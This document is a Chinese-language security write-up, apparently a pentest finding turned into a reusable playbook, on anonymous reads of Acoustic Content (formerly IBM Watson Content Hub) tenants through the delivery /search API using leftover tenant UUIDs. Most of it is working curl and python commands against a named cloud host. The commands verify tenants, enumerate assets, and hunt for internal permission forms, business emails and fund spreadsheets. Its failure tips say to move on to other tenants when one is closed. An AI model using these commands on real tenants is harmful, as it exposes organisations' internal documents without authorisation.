# Acoustic Content（原 IBM Watson Content Hub）delivery v1 /search 租户级匿名读取

## 0. 指纹与适用面
- 产品：Acoustic Content（IBM Watson Content Hub 迁移后的 SaaS）。API 网关 host 形如
  `content-<region>.content-cms.com`（本环境为 `content-us-7.content-cms.com`）。
- 该 host 的未匹配路径会回显上游标识，可直接确认产品与版本：
  ```json
  {"service":"prod-infra-api-dispatcher","version":"1.0.2185",
   "description":"Acoustic Content, API Dispatcher Component"}
  ```
  目标站常见以 `/api/wch`、`/api/*` 反代到该上游。
- 多租户模型：一个租户 = 一个 UUID，URL 形态
  `/api/<TENANT_UUID>/delivery/v1/{search,resources,...}`。
- **关键复用点 —— 迁移不换租户 UUID**：
  从旧 IBM Watson Content Hub（`my<N>.digitalexperience.ibm.com`）迁到 Acoustic 后，
  租户 UUID 保持不变。旧站前端、邮件模板、历史文档里遗留的 UUID，在新云域名上
  仍指向同一个租户；而旧站的访问控制并不会跟着迁过去，delivery 面默认对匿名开放。
  因此「从旧站捞一个 UUID」= 在云端拿到一个可匿名读的独立命名空间。
- 全流程零凭据：不需要 Cookie / Authorization / client id / API key。

## 1. 最小验证：这条 UUID 是不是真租户、里面有多少东西
```bash
HOST=content-us-7.content-cms.com
TENANT=<TENANT_UUID>
curl -sS --noproxy '*' -o t.json -w '%{http_code} %{size_download}\n' \
  "https://$HOST/api/$TENANT/delivery/v1/search?q=*:*&rows=1&fl=*"
python3 -c "import json;d=json.load(open('t.json'));print('numFound',d.get('numFound'));\
print(json.dumps(d.get('documents',[{}])[0],ensure_ascii=False)[:400])"
```
判据：
- HTTP 200 + `application/json` + `numFound` 为四位/五位数（本环境实测目标租户 42786，
  另一租户 77988）→ 匿名可读成立。
- 文档字段 `id/name/fileSize/path/resource` 齐全，`path` 多以 `/dxdam/` 开头。

## 2. 必做基线：排除「兜底/软 404 也返回 200」
```bash
RAND=00000000-0000-4000-8000-000000000000
curl -sS --noproxy '*' -i \
  "https://$HOST/api/$RAND/delivery/v1/search?q=*:*&rows=1" | head -20
```
实测：
```
HTTP/2 404
{"errors":[{"code":10010,"message":"10010: Failed to find document: <uuid>"}],
 "service":"tenant-registry-service"}
```
→ 随机 UUID 是 404、真实租户才是 200，说明 200 不是兜底响应。
（若随机 UUID 也 200/HTML，先怀疑代理或 WAF 干扰，见 §6。）

## 3. 资产面清点
```bash
# facet 分布：本环境用 classification / content-type 两个 facet
curl -sS --noproxy '*' \
  "https://$HOST/api/$TENANT/delivery/v1/search?q=*:*&rows=0&facet=<facet字段>"
# 邮件模板条数
curl -sS --noproxy '*' \
  "https://$HOST/api/$TENANT/delivery/v1/search?q=type:EmailTemplate&rows=1&fl=id,name"
```
本环境实测：asset 32230 / content 9530 / page 508；`type:EmailTemplate` 472 条。
邮件模板多 = 该租户被站点业务当 CMS 用，模板里常含内部链接与品牌/营销素材线索。

## 4. 定向捞敏感文档（真实价值所在）
```bash
curl -sS --noproxy '*' \
 "https://$HOST/api/$TENANT/delivery/v1/search?q=name:(*ABM*%20OR%20*perfil*%20OR%20*usuario*%20OR%20*sistema*%20OR%20*manual*)&rows=20&fl=id,name,fileSize,path,resource"
```
实测 `numFound=150`，命中内部「权限申请单 / ABM」文档（68,608B，
resource=`c6d083b4-2478-448f-99ad-d5ebae8d90ee`）。
这类租户（金融/企业 SaaS）常见命中面：
- 内部流程单、权限申请表（含系统名、申请人、编号）
- 基金/产品计算表（xlsx，文件名即带产品代号与期次）
- 业务邮件原件：
  ```bash
  curl -sS --noproxy '*' "https://$HOST/api/$TENANT/delivery/v1/search?q=name:(*.msg%20OR%20*.eml)&rows=10&fl=id,name,fileSize,path,resource"
  ```
  实测 `numFound=4`，含 2025 年促销邮件 `.msg`（2,000,896B）—— 说明该租户仍在被业务使用，
  不是纯历史死数据。
- 目录级枚举：`q=path:/dxdam/<目录前缀>/` 能把某个业务线的文档一次性拉出来。

## 5. 取正文（本轮未验证，方法保留）
Acoustic 标准资源下载形态（**需自行单发实测确认**）：
```
GET /api/<TENANT_UUID>/delivery/v1/resources/<resource_id>
```
`resource_id` 取搜索结果的 `resource` 字段。
⚠ 本条本次只验证到元数据（id/name/fileSize/path/resource），未实测资源正文下载
是否同样匿名；复用前先发 1 次确认（200 + 预期文件魔数），不要当成已证结论。

## 6. 常见失败原因
- `404` + `code 10010` `tenant-registry-service` → 租户 UUID 不存在（不是鉴权失败），换 UUID。
- `401/403` 或 JSON 提示需要 client id → 该租户已关闭 delivery 匿名，换租户，不要在这里纠缠。
- `200` 但 `numFound=0` → 租户确实存在，但内容为空/未发布。
- 返回 HTML 或自家代理错误页 → 漏加 `--noproxy '*'`，或目标站反代改写了路径。
- 经目标站 `/api/wch` 代理请求只露出「现役租户」时，要拿历史租户必须直连云域名
  `content-<region>.content-cms.com`（本次两租户的差异就在这里）。

## 7. 影响与边界
- 只读、匿名、零凭据。泄露面 = 文档元数据 + 文件名/路径/大小/资源 id。
  信息量往往已足够：内部流程单编号、产品名与期次、业务邮件主题与日期、内部目录结构。
- 本环境按名称关键词检索，未做全文检索面穷举，也未在其中检索到口令/密钥类材料。
- 定级 medium：内部文档与业务邮件暴露，但未直接取得账号、凭据或系统控制权。